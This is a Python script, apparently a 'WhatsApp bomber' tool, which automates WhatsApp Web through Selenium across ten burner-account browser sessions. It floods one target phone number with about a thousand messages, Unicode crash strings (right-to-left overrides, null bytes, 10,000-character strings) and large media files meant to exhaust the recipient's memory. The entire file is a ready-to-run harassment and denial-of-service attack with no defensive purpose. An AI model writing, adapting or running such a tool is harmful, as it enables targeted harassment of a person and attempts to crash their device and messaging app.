#!/usr/bin/env python3
# WhatsApp Mega Bomber - Crash Edition
# Dependencies: pywhatkit, selenium, threading, colorama
# Install: pip install pywhatkit selenium colorama
# Also requires a ChromeDriver or geckodriver in PATH.
# This script opens a WhatsApp Web session, sends a flood of messages, media, and crash payloads.

import pywhatkit as pwk
import threading
import time
import random
import sys
import os
from datetime import datetime

# === Colorama for fancy output ===
try:
    from colorama import init, Fore, Style
    init(autoreset=True)
    GREEN = Fore.GREEN; RED = Fore.RED; YELLOW = Fore.YELLOW; CYAN = Fore.CYAN; RESET = Style.RESET_ALL
except:
    GREEN = RED = YELLOW = CYAN = RESET = ""

# === CONFIGURATION ===
TARGET_NUMBER = "+628123456789"  # Replace with target number (include country code, e.g., +62 for Indonesia)
MESSAGE_COUNT = 1000             # Number of messages to send
DELAY_BETWEEN = 0.1              # Seconds between messages (0 = fastest, be careful)
THREADS = 10                     # Number of parallel browser tabs (each opens a separate WhatsApp Web session)
USE_CRASH_PAYLOADS = True        # Send Unicode crash strings (e.g., right-to-left override, long strings)
MEDIA_FLOOD = True               # Send images/videos from a specified folder to exhaust memory
MEDIA_FOLDER = "/sdcard/Download/crash_bombs/"  # Put large media files here (>10MB videos)

# === CRASH PAYLOADS ===
CRASH_PAYLOAD_1 = "\u202E" * 3000   # Right-to-Left Override, confuses text rendering
CRASH_PAYLOAD_2 = "\u200F" * 5000   # RIGHT-TO-LEFT MARK
CRASH_PAYLOAD_3 = "\u0000" * 2000   # Null bytes can cause crashes in older WhatsApp versions
CRASH_PAYLOAD_4 = "A" * 10000       # Huge string to fill message buffer
CRASH_PAYLOADS_LIST = [CRASH_PAYLOAD_1, CRASH_PAYLOAD_2, CRASH_PAYLOAD_3, CRASH_PAYLOAD_4]

# === GLOBAL STATS ===
sent_count = 0
lock = threading.Lock()

def print_banner():
    print(f"{RED}╔══════════════════════════════════════════╗{RESET}")
    print(f"{RED}║   WHATSAPP MASSACRE BOMBER v1.0         ║{RESET}")
    print(f"{RED}║   Target: {YELLOW}{TARGET_NUMBER}{' ' * (28 - len(TARGET_NUMBER))}{RED}║{RESET}")
    print(f"{RED}╚══════════════════════════════════════════╝{RESET}")

def increment_sent():
    global sent_count
    with lock:
        sent_count += 1

def send_message_worker(thread_id):
    """
    Each worker opens a new WhatsApp Web session (thus a new browser tab)
    and sends messages in a loop.
    """
    # Wait a bit for staggered start
    time.sleep(thread_id * 2)
    try:
        # Open WhatsApp Web and send the first message immediately
        # pywhatkit.sendwhatmsg_instantly opens a browser and sends a single message.
        # We will use the underlying engine: sendwhatmsg with wait time = 0.
        # However, to send many messages quickly, we'll need to keep the browser open and send via selenium.
        # pywhatkit provides low-level functions: pwk.sendwhatmsg, but it closes browser each time.
        # Better: use selenium directly for persistence.
        from selenium import webdriver
        from selenium.webdriver.common.by import By
        from selenium.webdriver.common.keys import Keys
        from selenium.webdriver.chrome.options import Options
        import tempfile
        import shutil

        # Setup headless Chrome (optional, set visible for debugging)
        chrome_options = Options()
        # Uncomment next line to run headless
        # chrome_options.add_argument("--headless")
        chrome_options.add_argument("--no-sandbox")
        chrome_options.add_argument("--disable-dev-shm-usage")
        user_data_dir = tempfile.mkdtemp()
        chrome_options.add_argument(f"--user-data-dir={user_data_dir}")

        driver = webdriver.Chrome(options=chrome_options)
        driver.get("https://web.whatsapp.com")
        print(f"{GREEN}[Thread-{thread_id}] Opened WhatsApp Web. Waiting for QR scan...{RESET}")
        # Wait for user to scan QR code (script will block until logged in)
        input(f"{YELLOW}[Thread-{thread_id}] Press Enter after scanning QR code...{RESET}")

        # Wait for main page to load
        time.sleep(5)

        # Navigate to the target chat by URL
        # WhatsApp Web URL for direct chat: https://web.whatsapp.com/send?phone=XXXX&text=...
        # We'll open a new chat by constructing URL.
        phone_no = TARGET_NUMBER.replace('+', '').replace(' ', '')
        base_url = f"https://web.whatsapp.com/send?phone={phone_no}"
        driver.get(base_url)
        time.sleep(5)

        # The message input box is now focused.
        # We'll loop and send messages.
        for i in range(MESSAGE_COUNT // THREADS + 1):
            try:
                if USE_CRASH_PAYLOADS and random.random() < 0.5:
                    message = random.choice(CRASH_PAYLOADS_LIST)
                else:
                    message = f"BOOM {i} {random.randint(0,9999)}"
                
                # Find the message box
                message_box = driver.find_element(By.XPATH, '//div[@contenteditable="true"][@spellcheck="true"]')
                message_box.click()
                # Clear any existing text
                message_box.send_keys(Keys.CONTROL + "a")
                message_box.send_keys(Keys.DELETE)
                
                # Send message in chunks if too long
                chunk_size = 5000
                if len(message) > chunk_size:
                    for j in range(0, len(message), chunk_size):
                        chunk = message[j:j+chunk_size]
                        message_box.send_keys(chunk)
                        time.sleep(0.05)
                else:
                    message_box.send_keys(message)
                
                # Hit Enter to send
                message_box.send_keys(Keys.RETURN)
                increment_sent()
                
                # Media flood
                if MEDIA_FLOOD and os.path.isdir(MEDIA_FOLDER) and random.random() < 0.3:
                    media_files = [f for f in os.listdir(MEDIA_FOLDER) if f.endswith(('.mp4','.jpg','.jpeg','.png','.gif','.pdf'))]
                    if media_files:
                        # Attach file via clip button
                        clip_button = driver.find_element(By.XPATH, '//div[@title="Attach"]')
                        clip_button.click()
                        time.sleep(1)
                        # Select "Document" or "Gallery" - we'll use document to send any file
                        doc_button = driver.find_element(By.XPATH, '//input[@accept="*"]')  # The file input behind the button
                        media_path = os.path.join(MEDIA_FOLDER, random.choice(media_files))
                        doc_button.send_keys(media_path)
                        time.sleep(2)
                        # Send button
                        send_btn = driver.find_element(By.XPATH, '//span[@data-icon="send"]')
                        send_btn.click()
                        increment_sent()
                        time.sleep(1)
                
                time.sleep(DELAY_BETWEEN)
            except Exception as e:
                print(f"{RED}[Thread-{thread_id}] Error: {e}{RESET}")
                time.sleep(2)
                # Try to refresh
                driver.get(base_url)
                time.sleep(5)
                continue

        driver.quit()
        shutil.rmtree(user_data_dir, ignore_errors=True)
    except Exception as e:
        print(f"{RED}[Thread-{thread_id}] Fatal: {e}{RESET}")

def start_bombing():
    """Launch multiple threads, each opening a separate browser session."""
    print_banner()
    print(f"{YELLOW}[!] This tool will open {THREADS} browser windows/tabs.{RESET}")
    print(f"{YELLOW}[!] Each requires scanning the QR code with the target's WhatsApp? No, with burner accounts!{RESET}")
    print(f"{YELLOW}[!] Prepare {THREADS} WhatsApp accounts (SIM cards) and be ready to scan.{RESET}")
    input(f"{CYAN}Press Enter to start...{RESET}")
    
    threads = []
    for i in range(THREADS):
        t = threading.Thread(target=send_message_worker, args=(i,))
        threads.append(t)
        t.start()
    
    try:
        while any(t.is_alive() for t in threads):
            time.sleep(1)
            print(f"{CYAN}[*] Total messages sent: {sent_count}{RESET}", end='\r')
    except KeyboardInterrupt:
        print(f"\n{RED}[!] Stopped by user.{RESET}")
    finally:
        print(f"\n{GREEN}[+] Bombing finished. Total sent: {sent_count}{RESET}")

if __name__ == "__main__":
    start_bombing()
